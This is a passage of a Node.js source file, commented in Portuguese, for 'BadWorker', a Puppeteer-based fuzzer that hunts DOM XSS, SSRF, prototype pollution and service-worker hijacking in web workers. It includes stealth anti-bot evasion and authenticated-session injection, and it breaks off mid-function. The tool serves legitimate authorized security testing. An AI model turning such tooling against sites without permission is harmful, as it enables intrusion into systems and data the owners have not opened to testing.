#!/usr/bin/env node

/**
 * ██████╗  █████╗ ██████╗     ██╗    ██╗ ██████╗ ██████╗ ██╗  ██╗███████╗██████╗
 * ██╔══██╗██╔══██╗██╔══██╗    ██║    ██║██╔═══██╗██╔══██╗██║ ██╔╝██╔════╝██╔══██╗
 * ██████╔╝███████║██║  ██║    ██║ █╗ ██║██║   ██║██████╔╝█████╔╝ █████╗  ██████╔╝
 * ██╔══██╗██╔══██║██║  ██║    ██║███╗██║██║   ██║██╔══██╗██╔═██╗ ██╔══╝  ██╔══██╗
 * ██████╔╝██║  ██║██████╔╝    ╚███╔███╔╝╚██████╔╝██║  ██║██║  ██╗███████╗██║  ██║
 * ╚═════╝ ╚═╝  ╚═╝╚═════╝      ╚══╝╚══╝  ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝
 *
 * 🔥 RUNTIME-CONFIRMED EDITION v5.2.0 🔥
 *
 * Filosofia: só reporta o que consegue PROVAR em tempo de execução.
 * Nada de inferência, nada de "potencial", nada que exija validação manual.
 *
 * O QUE FICA:
 *   ✅ DOM XSS confirmado por assinatura (sig_confirmed === true)
 *   ✅ Prototype Pollution confirmada (Object.prototype realmente contaminado)
 *   ✅ Worker crash (exceção real capturada durante fuzzing)
 *   ✅ BroadcastChannel echo com assinatura confirmada
 *   ✅ Cache poisoning com assinatura no corpo cacheado
 *   ✅ Secret Scanner (credencial hardcoded é objetiva)
 *   ✅ PoC Generator para cada finding confirmado
 *   ✅ Multi-target com concorrência, retry e resume
 *   ✅ Sessão autenticada (cookies / localStorage / Bearer)
 *   ✅ Stealth mode (puppeteer-extra-plugin-stealth)
 *   ✅ SW Fetch Hijacking (postMessage sem origin check → exfiltração de dados)
 *
 * O QUE SAIU (e por quê):
 *   ❌ Taint Analysis AST — inferência, impossível validar sem reprodução manual
 *   ❌ CSP Analyzer — análise de configuração, não de exploração
 *   ❌ CORS Analyzer — idem
 *   ❌ SRI Analyzer — idem
 *   ❌ Latent workers (importScripts estático) — nunca provado
 *   ❌ BC-ACCESSIBLE — todo canal é "acessível" por design da spec, não é vuln
 *   ❌ DOM sink "OBSERVED" sem assinatura — sink ativo ≠ vuln confirmada
 *   ❌ acorn / acorn-walk — não há mais AST no pipeline
 *
 * CRITÉRIO DE CORTE: o finding existe sem a assinatura do fuzzer?
 *   Sim → inferência → removido.
 *   Não → confirmação runtime → mantido.
 */

// ── Stealth mode ──────────────────────────────────────────────────────────────
let puppeteer;
let stealthAvailable = false;
try {
  const { default: puppeteerExtra } = await import('puppeteer-extra');
  const { default: StealthPlugin }  = await import('puppeteer-extra-plugin-stealth');
  puppeteerExtra.use(StealthPlugin());
  puppeteer        = puppeteerExtra;
  stealthAvailable = true;
} catch {
  const mod = await import('puppeteer');
  puppeteer  = mod.default;
}

import { readFileSync, writeFileSync, mkdirSync, existsSync } from 'fs';
import { join, basename } from 'path';

// ============================================================================
// COLORS & FORMATTING
// ============================================================================
const colors = {
  reset: '\x1b[0m', bright: '\x1b[1m', dim: '\x1b[2m',
  red: '\x1b[31m', green: '\x1b[32m', yellow: '\x1b[33m',
  blue: '\x1b[34m', magenta: '\x1b[35m', cyan: '\x1b[36m',
  white: '\x1b[37m', bgRed: '\x1b[41m',
};

const icons = {
  scan: '🔍', worker: '👷', vuln: '🔴', safe: '✅',
  warning: '⚠️', info: 'ℹ️', file: '📄', target: '🎯',
  code: '💻', shield: '🛡️', rocket: '🚀', fire: '🔥',
  check: '✓', cross: '✗', arrow: '→', bullet: '•',
  stats: '📊', report: '📋', save: '💾', time: '⏱️',
  ghost: '👻', bomb: '💣', star: '⭐', globe: '🌐',
};

function log(msg, color = 'reset', prefix = '') {
  const ts = new Date().toISOString().split('T')[1].split('.')[0];
  console.log(`${colors.dim}[${ts}]${colors.reset} ${prefix}${colors[color]}${msg}${colors.reset}`);
}

function banner() {
  console.clear();
  console.log('\n');
  log('██████╗  █████╗ ██████╗     ██╗    ██╗ ██████╗ ██████╗ ██╗  ██╗███████╗██████╗', 'cyan');
  log('██╔══██╗██╔══██╗██╔══██╗    ██║    ██║██╔═══██╗██╔══██╗██║ ██╔╝██╔════╝██╔══██╗', 'cyan');
  log('██████╔╝███████║██║  ██║    ██║ █╗ ██║██║   ██║██████╔╝█████╔╝ █████╗  ██████╔╝', 'cyan');
  log('██╔══██╗██╔══██║██║  ██║    ██║███╗██║██║   ██║██╔══██╗██╔═██╗ ██╔══╝  ██╔══██╗', 'cyan');
  log('██████╔╝██║  ██║██████╔╝    ╚███╔███╔╝╚██████╔╝██║  ██║██║  ██╗███████╗██║  ██║', 'cyan');
  log('╚═════╝ ╚═╝  ╚═╝╚═════╝      ╚══╝╚══╝  ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝', 'cyan');
  console.log('');
  log('🔥 RUNTIME-CONFIRMED EDITION v5.2.0 🔥', 'bright');
  log('Só reporta o que consegue PROVAR — zero inferência, zero falso positivo estrutural', 'magenta');
  console.log('');
  log('⚠️  FOR AUTHORIZED SECURITY TESTING ONLY', 'yellow', `${icons.warning} `);
  console.log('\n' + '═'.repeat(80) + '\n');
}

// ============================================================================
// BADWORKER — CORE CLASS
// ============================================================================
class BadWorker {
  constructor(url, options = {}) {
    this.url       = url;
    this.startTime = Date.now();
    this.options   = {
      headless:      options.headless !== false,
      timeout:       options.timeout  || 30000,
      waitTime:      options.waitTime || 5000,
      outputDir:     options.outputDir || './bad-worker-results',
      fuzzTimeout:   options.fuzzTimeout || 800,
      htmlReport:    options.htmlReport !== false,
      generatePoc:   options.generatePoc !== false,
      scanSecrets:   options.scanSecrets !== false,
      stealth:       options.stealth !== false,
      // Sessão autenticada
      cookies:          options.cookies          || null,
      localStorageData: options.localStorageData || null,
      authHeader:       options.authHeader       || null,
    };

    this.results = {
      scan_metadata: {
        tool:         'BadWorker Runtime-Confirmed',
        version:      '5.2.0',
        target:       this.url,
        start_time:   new Date().toISOString(),
        end_time:     null,
        duration_ms:  null,
        stealth_active: false,
        auth_mode:    'none',
      },
      // Inventário de workers detectados (informativo, não é finding)
      workers:     { active: [], blob: [] },
      shared_workers:      [],
      service_workers:     [],
      message_channels:    [],
      broadcast_channels:  [],
      postmessage_log:     [],

      // ── FINDINGS CONFIRMADOS (o que realmente importa) ────────────────────
      // Cada array abaixo só contém coisas provadas em runtime.

      // DOM XSS: assinatura do fuzzer chegou a um sink de DOM (innerHTML, eval, etc.)
      dom_xss_confirmed:   [],

      // Prototype Pollution: Object.prototype realmente contaminado após fuzzing
      proto_pollution:     [],

      // Worker crash: exceção real capturada durante envio de payload
      worker_crashes:      [],

      // BroadcastChannel echo: assinatura retornou via instância do app
      bc_echo_confirmed:   [],

      // Cache poisoning: assinatura encontrada no corpo de resposta cacheada
      cache_poison_confirmed: [],

      // SharedWorker crash: exceção real capturada durante fuzzing de SharedWorker
      shared_worker_crashes:  [],

      // SharedWorker echo: assinatura retornou via port.onmessage
      shared_worker_echo:     [],

      // SSRF confirmado: assinatura ou canary de SSRF usado como URL em fetch/XHR
      ssrf_confirmed:          [],

      // SW Fetch Hijacking: Service Worker aceita comando postMessage que altera
      // o destino de fetch — confirmado por requisição real com assinatura do fuzzer
      sw_fetch_hijack_confirmed: [],

      // Worker URL Injection (RSI): Worker usa valor controlável como URL de fetch/
      // sub-recurso — confirmado via CDP quando requisição de rede sai para canary domain
      worker_url_injection_confirmed: [],

      // Secrets: credenciais hardcoded no código de workers/bundles
      secret_findings:     [],

      // PoCs gerados
      poc_files:           [],

      // Score calculado ao final
      security_score: 100,
      risk_level:     'UNKNOWN',
    };
  }

  sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

  progressBar(current, total, label) {
    const pct    = Math.round((current / total) * 100);
    const filled = Math.round(pct / 2);
    const bar    = '█'.repeat(filled) + '░'.repeat(50 - filled);
    process.stdout.write(`\r${colors.cyan}${label}${colors.reset} [${bar}] ${pct}%`);
    if (current === total) console.log('');
  }

  // Wrapper sobre o log global que prefixa todas as mensagens internas com
  // [hostname] — essencial para separar saídas em scans concorrentes.
  _log(msg, color = 'reset', iconPrefix = '') {
    try {
      const hostname = new URL(this.url).hostname;
      log(msg, color, `${colors.cyan}[${hostname}]${colors.reset} ${iconPrefix}`);
    } catch {
      log(msg, color, iconPrefix);
    }
  }

  // ============================================================================
  // SESSION INJECTION
  // ============================================================================
  async _injectSession(page) {
    const authModes = [];

    if (this.options.cookies) {
      let cookieList = this.options.cookies;
      if (typeof cookieList === 'string') {
        // Resolução em 3 passos para strings:
        //   1. JSON inline    → --cookies='[{"name":"s","value":"x"}]'
        //   2. Caminho de arquivo → --cookies=/tmp/cookies.json
        //   3. key=value;...  → --cookies='sess=abc123; csrf=xyz'
        let parsed = null;

        // Passo 1: tentar JSON diretamente (inline)
        const trimmed = cookieList.trim();
        if (trimmed.startsWith('[') || trimmed.startsWith('{')) {
          try { parsed = JSON.parse(trimmed); } catch { /* não era JSON inline */ }
        }

        // Passo 2: tentar como caminho de arquivo
        if (!parsed) {
          try {
            parsed = JSON.parse(readFileSync(cookieList, 'utf8'));
          } catch (e) {
            // ENOENT → não é arquivo; outros erros de parse → arquivo mal formado
            if (e.code !== 'ENOENT') {
              this._log(`Arquivo de cookies mal formado: ${e.message}`, 'red', `${icons.cross} `);
            }
          }
        }

        // Passo 3: tentar formato key=value;key2=value2 (header Cookie clássico)
        if (!parsed && trimmed.includes('=')) {
          parsed = trimmed.split(';').map(pair => {
            const eq = pair.indexOf('=');
            if (eq < 1) return null;
            return { name: pair.slice(0, eq).trim(), value: pair.slice(eq + 1).trim() };
          }).filter(Boolean);
          if (parsed.length > 0)
            this._log(`Cookies parseados como key=value: ${parsed.length}`, 'dim', `${icons.info} `);
          else
            parsed = null;
        }

        if (!parsed) {
          this._log(`Não foi possível interpretar cookies — ignorado`, 'yellow', `${icons.warning} `);
        }
        cookieList = Array.isArray(parsed) ? parsed : (parsed ? [parsed] : []);
      }
      if (Array.isArray(cookieList) && cookieList.length > 0) {
        const domain = new URL(this.url).hostname;
        await page.setCookie(...cookieList.map(c => ({ domain, path: '/', ...c })));
        this._log(`Cookies injetados: ${cookieList.length}`, 'green', `${icons.check} `);
        authModes.push('cookies');
      }
    }

    if (this.options.localStorageData) {
      let lsData = this.options.localStorageData;
      if (typeof lsData === 'string') {
        // Resolução em 2 passos para strings:
        //   1. JSON inline    → --localstorage='{"token":"abc"}'
        //   2. Caminho de arquivo → --localstorage=/tmp/ls.json
        let parsed = null;

        const trimmed = lsData.trim();
        if (trimmed.startsWith('{') || trimmed.startsWith('[')) {
          try { parsed = JSON.parse(trimmed); } catch { /* não era JSON inline */ }
        }

        if (!parsed) {
          try {
            parsed = JSON.parse(readFileSync(lsData, 'utf8'));
          } catch (e) {
            if (e.code !== 'ENOENT')
              this._log(`Arquivo de localStorage mal formado: ${e.message}`, 'red', `${icons.cross} `);
            else
              this._log(`localStorage: arquivo não encontrado e não é JSON inline — ignorado`, 'yellow', `${icons.warning} `);
          }
        }

        lsData = parsed;
      }
      if (lsData && typeof lsData === 'object') {
        await page.evaluateOnNewDocument((data) => {
          for (const [k, v] of Object.entries(data))
            localStorage.setItem(k, typeof v === 'string' ? v : JSON.stringify(v));
        }, lsData);
        this._log(`localStorage preparado: ${Object.keys(lsData).length} chave(s)`, 'green', `${icons.check} `);
        authModes.push('localStorage');
      }
    }

    if (this.options.authHeader) {
      this._log(`Authorization header configurado`, 'green', `${icons.check} `);
      authModes.push('bearer');
    }

    this.results.scan_metadata.auth_mode = authModes.length ? authModes.join('+') : 'none';
    if (!authModes.length) this._log('Modo anônimo', 'dim', `${icons.info} `);
  }

  // ============================================================================
  // PHASE 1: DETECTION (Runtime hooks)
  // ============================================================================
  async phase1_detection() {
    this._log('═'.repeat(80), 'cyan');
    this._log('PHASE 1: WORKER DETECTION (Runtime)', 'bright', `${icons.scan} `);
    this._log('═'.repeat(80), 'cyan');
    console.log('');
    this._log(`Target: ${this.url}`, 'white', `${icons.target} `);

    const useStealthMode = this.options.stealth && stealthAvailable;
    if (useStealthMode) {
      this._log('Stealth mode ATIVO', 'green', `${icons.ghost} `);
      this.results.scan_metadata.stealth_active = true;
    } else if (this.options.stealth && !stealthAvailable) {
      this._log('Stealth solicitado mas puppeteer-extra não instalado', 'yellow', `${icons.warning} `);
    }

    this._log('Launching browser...', 'blue', `${icons.rocket} `);
    const browser = await puppeteer.launch({
      headless: this.options.headless ? 'new' : false,
      args: [
        '--no-sandbox', '--disable-setuid-sandbox',
        '--disable-web-security',
        '--disable-features=IsolateOrigins,site-per-process',
      ],
    });

    try {
      const page = await browser.newPage();
      await this._injectSession(page);
      await page.setRequestInterception(true);

      // ── Interceptador de rede CDP — página e iframes ─────────────────────
      // page.setRequestInterception + page.on('request') cobre o documento
      // principal e iframes. NÃO cobre fetches originados internamente por
      // Web Workers ou Service Workers (threads com contexto próprio).
      // Para Web Workers, veja o handler page.on('workercreated') abaixo.
      // Para SW Fetch Hijacking, o fetch-gatilho parte da página (coberto aqui).
      this._swCanaryHits = new Set();   // URLs canary que saíram pela rede (CDP-confirmed) — SW Hijack
      this._swCanaryUrls = new Set();   // URLs canary registradas pelo fuzzer de SW desta sessão
      this._rsiCanaryHits = new Set();  // URLs canary CDP-confirmed — Worker URL Injection (RSI)
      this._rsiCanaryUrls = new Set();  // URLs canary registradas pelo fuzzer RSI desta sessão

      page.on('request', req => {
        const reqUrl = req.url();

        // ── Detecção de SW Fetch Hijacking via CDP ────────────────────────────
        for (const canary of this._swCanaryUrls) {
          if (reqUrl.startsWith(canary) || reqUrl.includes(canary.replace('https://', ''))) {
            this._swCanaryHits.add(reqUrl);
            this._log(
              `CDP: requisição de rede para canary SW detectada → ${reqUrl.substring(0, 80)}`,
              'red', `  ${icons.bomb} `
            );
          }
        }

        // ── Detecção de Worker URL Injection (RSI) via CDP ────────────────────
        // Captura fetches/importScripts originados dentro do Worker thread quando
        // um valor controlável pelo atacante é usado como URL de sub-recurso.
        // A URL canary encodifica o leafKey no path (/f/<leafKey>.js) para permitir
        // correlação reversa: saber qual campo estrutural foi o vector de injecção.
        for (const canary of this._rsiCanaryUrls) {
          if (reqUrl.includes(canary)) {
            // Extrai o leafKey do path: /f/<leafKeySafe>.js → leafKeySafe → leafKey
            let leafKeySafe = null;
            try {
              const m = new URL(reqUrl).pathname.match(/^\/f\/([^/]+)\.js$/);
              if (m) leafKeySafe = m[1];
            } catch { /* URL malformada — ignora */ }
            this._rsiCanaryHits.add(JSON.stringify({ url: reqUrl, leafKeySafe }));
            this._log(
              `CDP: RSI confirmado → ${reqUrl.substring(0, 80)}${leafKeySafe ? ` [field: ${leafKeySafe.replace(/__/g, '.')}]` : ''}`,
              'red', `  ${icons.bomb} `
            );
          }
        }

        // ── Passagem normal da requisição ─────────────────────────────────────
        if (this.options.authHeader) {
          req.continue({ headers: { ...req.headers(), Authorization: this.options.authHeader } });
        } else {
          req.continue();
        }
      });

      // ── Captura DOM XSS confirmado em tempo real ────────────────────────────
      // Os sink hooks emitem [BW_XSS_HIT] via console.warn.
      // Só registramos se sig_found === true (assinatura do fuzzer no sink).
      page.on('console', msg => {
        const text = msg.text();

        // ── DOM XSS sink hit ──────────────────────────────────────────────────
        if (text.startsWith('[BW_XSS_HIT] ')) {
          try {
            const hit = JSON.parse(text.slice('[BW_XSS_HIT] '.length));
            if (!hit.sig_found) return;   // sink observado mas sem assinatura — descarta

            const finding = {
              id:            'DOM-XSS-CONFIRMED',
              title:         `DOM XSS Confirmado — sink: ${hit.sink}`,
              severity:      'CRITICAL',
              cvss:          9.3,
              cwe:           'CWE-79',
              owasp:         'A03:2021 – Injection',
              sink:          hit.sink,
              value_preview: hit.value_preview,
              timestamp:     hit.timestamp,
              exploitable:   true,
              proof:         'Assinatura do fuzzer encontrada no sink de DOM em tempo real',
            };
            this.results.dom_xss_confirmed.push(finding);
            this._log(`DOM XSS CONFIRMADO: sink=${hit.sink}`, 'red', `${icons.bomb} `);
            this._log(`  Preview: ${hit.value_preview?.substring(0, 80)}`, 'dim', `    ${icons.arrow} `);
          } catch { /* JSON malformado — ignora */ }
          return;
        }

        // ── fetch / XHR SSRF hit ──────────────────────────────────────────────
        // Emitido pelo hook de fetch/XHR quando a URL contém a assinatura do fuzzer
        // ou um canary SSRF conhecido. Só chegam aqui hits com confirmed === true.
        if (text.startsWith('[BW_SSRF_HIT] ')) {
          try {
            const hit = JSON.parse(text.slice('[BW_SSRF_HIT] '.length));
            // Deduplicação: mesma url_preview+method já reportada nesta sessão?
            // hit.url não existe no payload — o campo correto é url_preview.
            const dedupKey = `${hit.method}:${hit.url_preview}`;
            if (this._ssrfSeen?.has(dedupKey)) return;
            (this._ssrfSeen ??= new Set()).add(dedupKey);

            const finding = {
              id:          'SSRF-CONFIRMED',
              title:       `SSRF Confirmado — ${hit.method} para "${hit.url_preview}"`,
              severity:    'HIGH',
              cvss:        8.6,
              cwe:         'CWE-918',
              owasp:       'A10:2021 – Server-Side Request Forgery',
              method:      hit.method,
              url_preview: hit.url_preview,
              canary_type: hit.canary_type,
              api:         hit.api,
              timestamp:   hit.timestamp,
              exploitable: true,
              proof:       `Assinatura/canary SSRF encontrado como URL de ${hit.api} em runtime`,
            };
            this.results.ssrf_confirmed.push(finding);
            this._log(`SSRF CONFIRMADO: ${hit.method} ${hit.url_preview} [${hit.api}]`, 'red', `${icons.bomb} `);
          } catch { /* JSON malformado — ignora */ }
        }
      });

      // Fecha dialogs (alert/confirm) para não travar o fuzzer
      page.on('dialog', async dialog => {
        this._log(`Dialog [${dialog.type()}]: "${dialog.message().substring(0, 60)}" — descartado`, 'yellow', `${icons.warning} `);
        try { await dialog.dismiss(); } catch { /* já fechado */ }
      });

      // ── Worker CDP session — Network listener directo ─────────────────────
      // page.on('request') NÃO captura fetches originados dentro de Web Workers
      // (WorkerGlobalScope é um target CDP separado; o NetworkManager da página
      // nunca recebe addClient para sessões de worker — confirmado em
      // puppeteer-core v23 CdpWebWorker.js / FrameManager.onAttachedToTarget).
      //
      // Solução: quando Puppeteer emite 'workercreated' (worker target attached),
      // habilitamos Network.enable na sessão CDP do worker e subscrevemos
      // Network.requestWillBeSent directamente nessa sessão.
      // Isso captura todos os fetch()/XHR/importScripts() disparados dentro
      // do thread do worker — incluindo os originados por payloads RSI.
      page.on('workercreated', async worker => {
        try {
          const workerClient = worker.client;   // CdpCDPSession do worker
          if (!workerClient) return;

          // Habilita o domínio Network nesta sessão de worker
          await workerClient.send('Network.enable').catch(() => {/* worker pode já ter terminado */});

          workerClient.on('Network.requestWillBeSent', event => {
            const reqUrl = event.request?.url ?? '';
            if (!reqUrl) return;

            // ── RSI canary check ────────────────────────────────────────────
            for (const canary of this._rsiCanaryUrls) {
              if (reqUrl.includes(canary)) {
                let leafKeySafe = null;
                try {
                  const m = new URL(reqUrl).pathname.match(/^\/f\/([^/]+)\.js$/);
                  if (m) leafKeySafe = m[1];
                } catch { /* URL malformada */ }
                this._rsiCanaryHits.add(JSON.stringify({ url: reqUrl, leafKeySafe }));
                this._log(
                  `Worker-CDP: RSI confirmado → ${reqUrl.substring(0, 80)}${leafKeySafe ? ` [field: ${leafKeySafe.replace(/__/g, '.')}]` : ''}`,
                  'red', `  ${icons.bomb} `
                );
              }
            }

            // ── SW canary check (workers que actuam como proxy interno) ─────
            for (const canary of this._swCanaryUrls) {
              if (reqUrl.startsWith(canary) || reqUrl.includes(canary.replace('https://', ''))) {
                this._swCanaryHits.add(reqUrl);
                this._log(
                  `Worker-CDP: canary SW detectado → ${reqUrl.substring(0, 80)}`,
                  'red', `  ${icons.bomb} `
                );
              }
            }
          });

          this._log(`Worker CDP session activa: ${worker.url?.()?.substring(0, 60) ?? '(blob)'}`, 'dim', `  ${icons.worker} `);
        } catch { /* worker destruído antes da subscrição — sem consequências */ }
      });

      // ── Hooks injetados na página ─────────────────────────────────────────
      await page.evaluateOnNewDocument(() => {
        const OrigWorker         = window.Worker;
        const OrigSharedWorker   = window.SharedWorker;
        const OrigBlob           = window.Blob;
        const OrigURL            = window.URL;
        const OrigMessageChannel   = window.MessageChannel;
        const OrigBroadcastChannel = window.BroadcastChannel;

        // ── Rastreamento de instâncias ──────────────────────────────────────
        window.__ACTIVE_WORKER_INSTANCES__ = [];
        window.__DETECTED_WORKERS__        = [];
        window.__SHARED_WORKERS__          = [];
        window.__ACTIVE_SHARED_WORKER_INSTANCES__ = []; // instâncias vivas para fuzzing
        window.__SERVICE_WORKERS__         = [];
        window.__MESSAGE_CHANNELS__        = [];
        window.__BROADCAST_CHANNELS__      = [];
        window.__BROADCAST_CHANNEL_INSTANCES__ = [];
        window.__BC_MESSAGE_LOG__          = [];
        window.__POSTMESSAGE_LOG__         = [];
        window.__BLOB_WORKERS__            = new Map();
        window.__CACHE_PUTS__              = [];

        const blobContents = new Map();
        // Serialização segura: suporta referências circulares e tipos não-serializáveis.
        const safeClone = (val, depth = 0) => {
          if (depth > 4) return '[max-depth]';
          if (val === null || val === undefined) return val;
          const t = typeof val;
          if (t === 'number' || t === 'boolean' || t === 'string') return val;
          if (t === 'function') return '[Function]';
          if (t === 'bigint') return val.toString();
          if (val instanceof ArrayBuffer) return `[ArrayBuffer:${val.byteLength}]`;
          if (ArrayBuffer.isView(val)) return `[${val.constructor.name}:${val.byteLength}]`;
          if (val instanceof MessagePort) return '[MessagePort]';
          if (Array.isArray(val)) {
            try { return val.map(v => safeClone(v, depth + 1)); } catch { return '[Array]'; }
          }
          if (t === 'object') {
            try {
              const out = {};
              const seen = new WeakSet();
              const fill = (src, dst, d) => {
                if (seen.has(src)) { dst['[circular]'] = true; return; }
                seen.add(src);
                for (const k of Object.keys(src)) {
                  let v;
                  try { v = src[k]; } catch { dst[k] = '[getter-error]'; continue; }
                  try { dst[k] = safeClone(v, d + 1); } catch { dst[k] = '[error]'; }
                }
              };
              fill(val, out, depth);
              return out;
            } catch { return '[Object]'; }
          }
          return '[unknown]';
        };

        // ── Blob hook ───────────────────────────────────────────────────────
        // Consolida TODOS os fragmentos do array de partes antes de inspecionar.
        // Builds Webpack/Vite fragmentam o código em múltiplas strings; alguns
        // bundlers emitem partes como Uint8Array/ArrayBuffer (decodificado UTF-8).
        window.Blob = function(...args) {
          const blob = new OrigBlob(...args);
          const parts = args[0];
          if (!Array.isArray(parts) || parts.length === 0) return blob;

          let content = '';
          try {
            for (const part of parts) {
              if (typeof part === 'string') {
                content += part;
              } else if (part instanceof ArrayBuffer || ArrayBuffer.isView(part)) {
                // Decodifica bytes como UTF-8 best-effort; ignora erros de encoding
                try {
                  const bytes = part instanceof ArrayBuffer
                    ? new Uint8Array(part)
                    : new Uint8Array(part.buffer, part.byteOffset, part.byteLength);
                  content += new TextDecoder('utf-8', { fatal: false }).decode(bytes);
                } catch { /* fragmento binário puro — ignora */ }
              }
              // Blob aninhado não é inspecionável de forma síncrona — pulado intencionalmente
            }
          } catch { return blob; }

          if (!content) return blob;

          const isWorkerLike =
            content.includes('self.') ||
            content.includes('postMessage') ||
            content.includes('onmessage') ||
            content.includes('importScripts') ||
            content.includes('addEventListener') ||
            content.includes('WorkerGlobalScope');

          if (isWorkerLike) {
            const id = Math.random().toString(36).substr(2, 9);
            // Trunca a 512 KB para não explodir a Map em workers gigantes gerados por bundlers
            const stored = content.length > 524_288
              ? content.slice(0, 524_288) + '[…truncated]'
              : content;
            blobContents.set(id, { content: stored, size: content.length, timestamp: Date.now() });
            blob.__blobId = id;
          }
          return blob;
        };

        const _origCreateObjectURL = OrigURL.createObjectURL;
        window.URL.createObjectURL = function(blob) {
          const url = _origCreateObjectURL.call(this, blob);
          if (blob.__blobId) {
            const data = blobContents.get(blob.__blobId);
            if (data) window.__BLOB_WORKERS__.set(url, data);
          }
          return url;
        };

        // ── Cache API hook ──────────────────────────────────────────────────
        const _cacheOpen = window.caches?.open?.bind(window.caches);
        if (_cacheOpen) {
          window.caches.open = async function(name) {
            const cache = await _cacheOpen(name);
            const _put  = cache.put.bind(cache);
            cache.put   = async function(req, res) {
              try {
                const url = typeof req === 'string' ? req
                          : req instanceof Request  ? req.url : String(req);
                let bodyPreview = null;
                if (res && typeof res.clone === 'function') {
                  try { bodyPreview = await res.clone().text().then(t => t.slice(0, 500)); }
                  catch (_) { /* ignora */ }
                }
                window.__CACHE_PUTS__.push({ cacheName: name, requestUrl: url, bodyPreview, timestamp: Date.now() });
              } catch (_) { /* hook não deve quebrar o fluxo */ }
              return _put(req, res);
            };
            return cache;
          };
        }

        // ── postMessage proto hook (page→worker) ────────────────────────────
        window.__POSTMESSAGE_LOG__ = [];
        const _origPM = OrigWorker.prototype.postMessage;
        OrigWorker.prototype.postMessage = function(data, transfer) {
          try { window.__POSTMESSAGE_LOG__.push({ direction: 'page→worker', data: safeClone(data), timestamp: Date.now() }); }
          catch { /* ignora não-serializáveis */ }
          return _origPM.call(this, data, transfer);
        };

        // ── Worker hook ─────────────────────────────────────────────────────
        window.Worker = function(...args) {
          const worker = new OrigWorker(...args);
          window.__ACTIVE_WORKER_INSTANCES__.push(worker);
          const info = {
            url: args[0], options: args[1], timestamp: Date.now(),
            isBlob: args[0]?.startsWith('blob:'), isDataURL: args[0]?.startsWith('data:'),
            type: 'web-worker',
          };
          if (info.isBlob) {
            const bd = window.__BLOB_WORKERS__?.get(args[0]);
            if (bd) { info.blobContent = bd.content; info.blobSize = bd.size; }
          }
          window.__DETECTED_WORKERS__.push(info);

          // worker→page logger
          worker.addEventListener('message', evt => {
            try { window.__POSTMESSAGE_LOG__.push({ direction: 'worker→page', data: safeClone(evt.data), timestamp: Date.now() }); }
            catch { /* ignora */ }
          });
          return worker;
        };

        // ── SharedWorker hook ───────────────────────────────────────────────
        if (typeof OrigSharedWorker !== 'undefined') {
          window.SharedWorker = function(...args) {
            const sw = new OrigSharedWorker(...args);
            // Abre o port e instala logger para capturar respostas (echo detection)
            sw.port.start();
            sw.port.addEventListener('message', evt => {
              try {
                window.__POSTMESSAGE_LOG__.push({
                  direction: 'sharedworker→page',
                  data: safeClone(evt.data),
                  timestamp: Date.now(),
                });
              } catch { /* ignora */ }
            });
            window.__SHARED_WORKERS__.push({ url: args[0], name: args[1], timestamp: Date.now() });
            window.__ACTIVE_SHARED_WORKER_INSTANCES__.push(sw);
            return sw;
          };
        }

        // ── MessageChannel hook ─────────────────────────────────────────────
        if (typeof OrigMessageChannel !== 'undefined') {
          window.MessageChannel = function() {
            const mc = new OrigMessageChannel();
            window.__MESSAGE_CHANNELS__.push({ timestamp: Date.now() });
            return mc;
          };
        }

        // ── BroadcastChannel hook ───────────────────────────────────────────
        if (typeof OrigBroadcastChannel !== 'undefined') {
          window.__ORIG_BC__ = OrigBroadcastChannel;
          window.BroadcastChannel = function(name) {
            const bc = new OrigBroadcastChannel(name);
            window.__BROADCAST_CHANNELS__.push({ name, timestamp: Date.now() });
            window.__BROADCAST_CHANNEL_INSTANCES__.push({ name, bc });

            // Monitora apenas saídas (app → canal) para detectar eco real
            const _origBcPM = bc.postMessage.bind(bc);
            bc.postMessage = function(data, ...rest) {
              try { window.__BC_MESSAGE_LOG__.push({ channel: name, direction: 'sent-by-app', data: safeClone(data), timestamp: Date.now() }); }
              catch { /* ignora */ }
              return _origBcPM(data, ...rest);
            };
            return bc;
          };
        }

        // ── ServiceWorker hook ──────────────────────────────────────────────
        // Além de registrar o SW, expõe o canal de postMessage para o fuzzer
        // e captura as requisições de fetch que o SW intercepta, incluindo
        // a URL final (após possível reescrita) e headers relevantes.
        window.__SW_FETCH_LOG__            = [];   // requisições interceptadas pelo SW
        window.__SW_PM_SENT__              = [];   // comandos enviados pelo fuzzer ao SW
        window.__ACTIVE_SW_REGISTRATION__  = null; // registration viva para postMessage
        if ('serviceWorker' in navigator) {
          const _origReg = navigator.serviceWorker.register.bind(navigator.serviceWorker);
          navigator.serviceWorker.register = function(...args) {
            window.__SERVICE_WORKERS__ = window.__SERVICE_WORKERS__ || [];
            window.__SERVICE_WORKERS__.push({ url: args[0], options: args[1], timestamp: Date.now() });
            const regPromise = _origReg(...args);
            // Guarda a registration para uso no fuzzer
            regPromise.then(reg => { window.__ACTIVE_SW_REGISTRATION__ = reg; }).catch(() => {});
            return regPromise;
          };
          // Escuta mensagens que o SW eventualmente envie de volta (para detecção de eco)
          navigator.serviceWorker.addEventListener('message', evt => {
            try {
              window.__SW_FETCH_LOG__.push({
                source: 'sw→page',
                data: safeClone(evt.data),
                timestamp: Date.now(),
              });
            } catch { /* ignora */ }
          });
        }

        // ── DOM Sink Hooks (DOM XSS Reverse Flow) ──────────────────────────
        // Emite [BW_XSS_HIT] via console.warn APENAS quando sig_found === true.
        // O listener page.on('console') filtra isso e só registra confirmados.
        (function installSinkHooks() {
          const emitHit = (sink, value, extra) => {
            let safeValue;
            try { safeValue = String(value).substring(0, 300); } catch { safeValue = '[non-stringifiable]'; }
            const hit = {
              sink, value_preview: safeValue,
              sig_found: !!(window.__BW_FUZZ_SIG__ && safeValue.includes(window.__BW_FUZZ_SIG__)),
              timestamp: Date.now(), ...extra,
            };
            // Emite sempre — o listener Node.js descarta os sem sig_found
            try { console.warn('[BW_XSS_HIT] ' + JSON.stringify(hit)); } catch {}
          };

          ['innerHTML', 'outerHTML'].forEach(prop => {
            const desc = Object.getOwnPropertyDescriptor(Element.prototype, prop);
            if (!desc?.set) return;
            const origSet = desc.set;
            Object.defineProperty(Element.prototype, prop, {
              configurable: true, enumerable: desc.enumerable, get: desc.get,
              set(v) { emitHit(prop, v, { tag: this.tagName }); return origSet.call(this, v); },
            });
          });

          const origIAH = Element.prototype.insertAdjacentHTML;
          if (origIAH) {
            Element.prototype.insertAdjacentHTML = function(pos, text) {
